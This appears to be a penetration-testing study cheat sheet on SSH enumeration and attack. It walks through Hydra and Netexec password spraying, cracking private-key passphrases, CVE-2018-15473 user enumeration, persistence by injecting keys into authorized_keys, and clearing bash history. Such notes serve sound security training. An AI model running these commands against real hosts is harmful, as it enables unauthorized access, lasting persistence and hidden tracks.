# 🔐 02_SSH
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

## 02 — SSH Enumeration & Attacks

> [!TLDR]
> **WHEN:** Port 22 (SSH) is open.
>
> **FLOW:** BANNER GRAB → AUTH CHECK → USER ENUM → BRUTE FORCE / KEY CRACK → PERSISTENCE
>
> **PRIMARY CHECKS:** `ssh -v`, `hydra`, `ssh2john`, `netexec`
>
> **GOAL:** Gain shell access via credentials/keys, map internal hosts via `known_hosts`, or establish persistence.

---

## 🎯 OBJECTIVE

Identify valid users, determine authentication mechanisms (password vs. key), exploit weak credentials or encrypted keys, and leverage post-exploitation artifacts for lateral movement.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Scripting Engine (NSE)
nmap -p 22 --script ssh-hostkey,ssh-auth-methods,ssh2-enum-algos 172.16.5.25 -oA ssh_enum

# SSH Audit (Comprehensive config check)
ssh-audit 172.16.5.25
```

## Manual

### Banner & Auth Methods

```bash
# Verbose connection (reveals auth methods without logging in)
ssh -v user@172.16.5.25

# Check supported auth methods explicitly
ssh -o "PreferredAuthentications=none" user@172.16.5.25

# Raw banner grab
nc -nv 172.16.5.25 22
```

> [!CHECK]  
> **Look for:**
> - `OpenSSH_7.4p1` (Version specific exploits).
> - `Authentications that can continue: publickey,password` (Both allowed).
> - `Authentications that can continue: publickey` (Password disabled → Brute force will fail).
> - Weak ciphers: `arcfour`, `3des-cbc`.

---

# 🧭 02 — DECISION TREE

```text
                     SSH PORT OPEN
                          │
                          ▼
                 Auth Methods?
                    │           │
             Pass+Key Allowed   Key Only
                    │           │
                    ▼           ▼
              User Enum?      Find Private Keys
              (Old Versions)  (Web/FTP/Backups)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Brute Force     Move On
              (Hydra/Netexec)   │
                    │         FAIL
                    ▼           │
              Success?        Check CVEs
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Shell Access    Try Default Creds
                              (root/root, admin/admin)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Password Brute Force

> [!WHEN]  
> Password authentication is enabled and you have a username list.

### CHECK

```bash
# Verify password auth is active
ssh -v test@172.16.5.25 2>&1 | grep "keyboard-interactive\|password"
```

### EXPLOIT

```bash
# Hydra (Targeted)
hydra -l forend -P /usr/share/seclists/Passwords/darkweb2017-top1000.txt ssh://172.16.5.25 -t 4

# Netexec (Subnet Spray)
netexec ssh 192.168.1.0/24 -u users.txt -p passwords.txt
```

> [!WARNING]  
> SSH brute-forcing is slow. Use `-t 4` in Hydra to limit threads if the server is unstable.

### VERIFY

```bash
netexec ssh 172.16.5.25 -u forend -p Klmcargo2 -x "id"
```

---

## Attack Vector 2 — Private Key Exploitation

> [!WHEN]  
> You found an `id_rsa` file during web/FTP enumeration.

### CHECK

```bash
# Check permissions (Must be 600)
ls -la id_rsa
chmod 600 id_rsa
```

### EXPLOIT

```bash
# Attempt login
ssh -i id_rsa forend@172.16.5.25

# If key is encrypted (passphrase protected)
ssh2john id_rsa > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# OR Hashcat (Mode 22921)
hashcat -m 22921 hash.txt rockyou.txt
```

### NEXT

```text
Passphrase Cracked?
 ├── YES → Login with key
 └── NO  → Try other users with same key
```

---

## Attack Vector 3 — User Enumeration (Legacy)

> [!WHEN]  
> Target runs OpenSSH < 7.7 (Vulnerable to CVE-2018-15473).

### CHECK

```bash
ssh -V
# Output: OpenSSH_7.4p1 ...
```

### EXPLOIT

```bash
# Metasploit Timing-Based Enum
use auxiliary/scanner/ssh/ssh_enumusers
set USER_FILE /usr/share/seclists/Usernames/Names/names.txt
run

# Nmap Script
nmap -p 22 --script ssh-brute --script-args userdb=users.txt 172.16.5.25
```

> [!WARNING]  
> Modern OpenSSH versions do not leak user validity via timing errors.

---

## Attack Vector 4 — Post-Exploitation & Persistence

> [!WHEN]  
> You have gained initial access.

### ACTION

```bash
# Map Internal Network via known_hosts
cat ~/.ssh/known_hosts
ssh-keyscan -f ~/.ssh/known_hosts > new_targets.txt

# Check for other authorized users
cat ~/.ssh/authorized_keys

# Inject Public Key for Persistence
echo "ssh-rsa AAAA[your-pub-key]" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```

### VERIFY

```bash
# Test persistence from attack box
ssh -i your_private_key user@172.16.5.25
```

---

# 🧪 04 — VERIFICATION

After access:

```bash
# Verify shell stability
whoami
hostname
id
cat /etc/passwd
```

> [!SUCCESS]  
> You have an interactive shell. **Stabilize it** immediately (see **12_SHELLS_PAYLOADS**).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove any uploaded tools or keys if required by RoE. Restore `authorized_keys` if modified.

```bash
# Clear history
history -c
rm ~/.bash_history

# Remove injected key
sed -i '/your-pub-key/d' ~/.ssh/authorized_keys
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SSH ATTACKS
│
├── Check Auth Methods (-v)
├── Brute Force (Hydra/Netexec)
├── Key Login (Found id_rsa)
├── Crack Key Passphrase (ssh2john)
├── User Enum (If Old Version)
└── Post-Exploit (known_hosts/authorized_keys)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Verbose Connect|`ssh -v user@172.16.5.25`|
|Check Auth Methods|`ssh -o "PreferredAuthentications=none" user@172.16.5.25`|
|Brute Force|`hydra -L users.txt -P pass.txt ssh://172.16.5.25 -t 4`|
|Key Login|`ssh -i key.pem user@172.16.5.25`|
|Fix Key Perms|`chmod 600 key.pem`|
|Crack Key|`ssh2john key > hash && john hash`|
|User Enum|`ssh-audit 172.16.5.25` or `msf ssh_enumusers`|
|Post-Exploit|`cat ~/.ssh/known_hosts`|
|Persistence|`echo "pub-key" >> ~/.ssh/authorized_keys`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Brute Force|Failed login logs|Fail2ban, Key-only auth|
|User Enum|Timing analysis|Upgrade OpenSSH > 7.7|
|Weak Keys|Public key exposure|Use strong passphrases|
|Default Creds|Login attempts|Change default passwords|
|Weak Ciphers|Nmap audit|Disable `arcfour`, `3des`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **SSH is usually well-hardened.** If you can’t brute force it, look for keys elsewhere (web dirs, backups) or enumerate users via other services (SMTP, SMB). Post-exploitation, `known_hosts` is a goldmine for lateral movement.

> [!TLDR]  
> **1. Check Version/Auth → 2. Brute Force/Keys → 3. Crack Passphrases → 4. Map Network (known_hosts) → 5. Persist (authorized_keys).**

---

Next: **03_SMTP**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

